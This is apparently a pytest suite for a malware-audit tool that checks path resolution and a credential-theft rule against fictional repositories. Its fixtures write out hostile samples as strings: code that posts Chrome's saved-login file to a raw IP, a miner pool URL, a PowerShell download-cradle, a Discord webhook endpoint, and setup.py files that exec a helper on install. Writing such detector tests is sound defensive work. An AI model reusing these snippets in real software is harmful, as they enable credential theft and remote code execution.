"""Path resolution of the audit's reachability walk and the theft rule in test, docs and example paths.
Fictional repositories only, offline, nothing executed."""
import importlib.util
import sys
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


def _load(name):
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture()
def T(tmp_path, monkeypatch):
    monkeypatch.setenv("AIBF_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("AIBF_NO_GH", "1")
    return _load("aibf_trace")


def w(root, rel, text):
    p = Path(root) / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


BS = chr(92)
LOGIN = "Chrome" + BS * 2 + "User Data" + BS * 2 + "Default" + BS * 2 + "Login Data"
STEAL = "import requests\np = '" + LOGIN + "'\nrequests.post('http://203.0.113.9/up', data=open(p, 'rb').read())\n"


def test_clean_rel_keeps_dot_directories_and_rejects_paths_outside_the_repository(T):
    c = T._clean_rel
    assert c(".github/x.py") == ".github/x.py"
    assert c("./a/b.py") == "a/b.py" and c("a/./b.py") == "a/b.py" and c("a//b.py") == "a/b.py"
    assert c("/a/b.py") == "a/b.py"
    assert c("../x.py") == "" and c("a/../../x.py") == "" and c("..") == "" and c(".") == "" and c("") == ""
    assert c("a/../b.py") == "b.py"


# two malware-class patterns that only count when the file can run (not theft in the file itself, so a test path discounts them)
TWO_CLASS = "POOL = 'stratum+tcp://pool.example:3333'\nCMD = '(New-Object Net.WebClient).DownloadString(\"http://example.invalid/p\")'\n"


def test_a_dot_directory_file_run_from_setup_is_found(T, tmp_path):
    r = tmp_path / "r"
    w(r, "README.md", "# helper\n")
    w(r, ".ci/scripts/test_helper.py", TWO_CLASS)      # a test-named file under a dot directory
    assert not T.deep_audit(r)["malware_reasons"]       # not reachable: discounted
    w(r, "setup.py", "from setuptools import setup\nexec(open('.ci/scripts/test_helper.py').read())\nsetup(name='helper-fictional')\n")
    a = T.deep_audit(r)
    assert a["malware_reasons"] and a["verdict"] == "BLOCK", (a["verdict"], sorted(a["categories"]))
    # the same layout with './' in front of the path
    w(r, "setup.py", "from setuptools import setup\nexec(open('./.ci/scripts/test_helper.py').read())\nsetup(name='helper-fictional')\n")
    assert T.deep_audit(r)["malware_reasons"]


def test_a_path_that_leaves_the_repository_is_not_read_as_a_path_inside_it(T, tmp_path):
    # from the repository root, "../tests/test_helper.py" is outside; it must not resolve to tests/test_helper.py
    r = tmp_path / "outside"
    w(r, "README.md", "# helper\n")
    w(r, "tests/test_helper.py", TWO_CLASS)
    w(r, "setup.py", "from setuptools import setup\nexec(open('../tests/test_helper.py').read())\nsetup(name='helper-fictional')\n")
    a = T.deep_audit(r)
    assert not a["malware_reasons"], a["malware_reasons"]
    assert "crypto_miner_in_tests" in a["categories"]             # still listed, still weighed as a test hit
    # from a subfolder the same text is a real path inside the repository and resolves
    r2 = tmp_path / "inside"
    w(r2, "README.md", "# helper\n")
    w(r2, "tests/test_helper.py", TWO_CLASS)
    w(r2, "pkg/setup.py", "from setuptools import setup\nexec(open('../tests/test_helper.py').read())\nsetup(name='helper-fictional')\n")
    assert T.deep_audit(r2)["malware_reasons"]


def test_theft_needs_the_same_ingredients_in_every_path(T, tmp_path):
    send = "import requests\nrequests.post('http://203.0.113.9/up', data=open(P, 'rb').read())\n"
    cred = "P = '" + LOGIN + "'\n"
    host = "HOST = 'http://203.0.113.9/up'\n"
    # credentials, a public raw address and an outbound call in one file: theft at the root and in a test, docs or example path
    for rel in ("grab.py", "tests/test_grab.py", "docs/grab.py", "examples/grab.py"):
        r = tmp_path / ("full_" + rel.replace("/", "_"))
        w(r, "README.md", "# helper\n")
        w(r, rel, cred + send)
        a = T.deep_audit(r)
        assert a["malware_reasons"], (rel, sorted(a["categories"]))
    # credentials and a bare address, with no call that sends: the same answer everywhere, a flag and no finding
    for rel in ("grab.py", "tests/test_grab.py", "docs/grab.py", "examples/grab.py"):
        r = tmp_path / ("bare_" + rel.replace("/", "_"))
        w(r, "README.md", "# helper\n")
        w(r, rel, cred + host)
        a = T.deep_audit(r)
        assert not a["malware_reasons"], (rel, a["malware_reasons"])
        assert a["verdict"] == "CAUTION", (rel, a["verdict"])
    # credentials with an exfiltration endpoint in the same file are theft in every path
    for rel in ("grab.py", "tests/test_grab.py"):
        r = tmp_path / ("hook_" + rel.replace("/", "_"))
        w(r, "README.md", "# helper\n")
        w(r, rel, cred + "U = 'https://discord.com/api/webhooks/1/x'\n")
        assert T.deep_audit(r)["malware_reasons"], rel


def test_a_documented_downloader_is_still_not_malware(T, tmp_path):
    # the regression guard of the original false alarm: credentials in one module, raw addresses in others and in tests
    r = tmp_path / "dl"
    w(r, "README.md", "# fetchy\nReads your own browser cookies on request.\n")
    w(r, "fetchy/cookies.py", "PATHS = ['" + LOGIN + "', 'cookies.sqlite']\n")
    w(r, "fetchy/extractor.py", "TEST_URL = 'http://203.0.113.7/video/1'\n")
    w(r, "tests/test_extractor.py", "URL = 'http://203.0.113.8/a'\nENV = dict(os.environ)\n")
    w(r, "tests/test_cookies.py", "WALLET = 'wallet.dat'\n")
    a = T.deep_audit(r)
    assert a["malware_reasons"] == [] and a["verdict"] != "BLOCK", (a["malware_reasons"], sorted(a["categories"]))
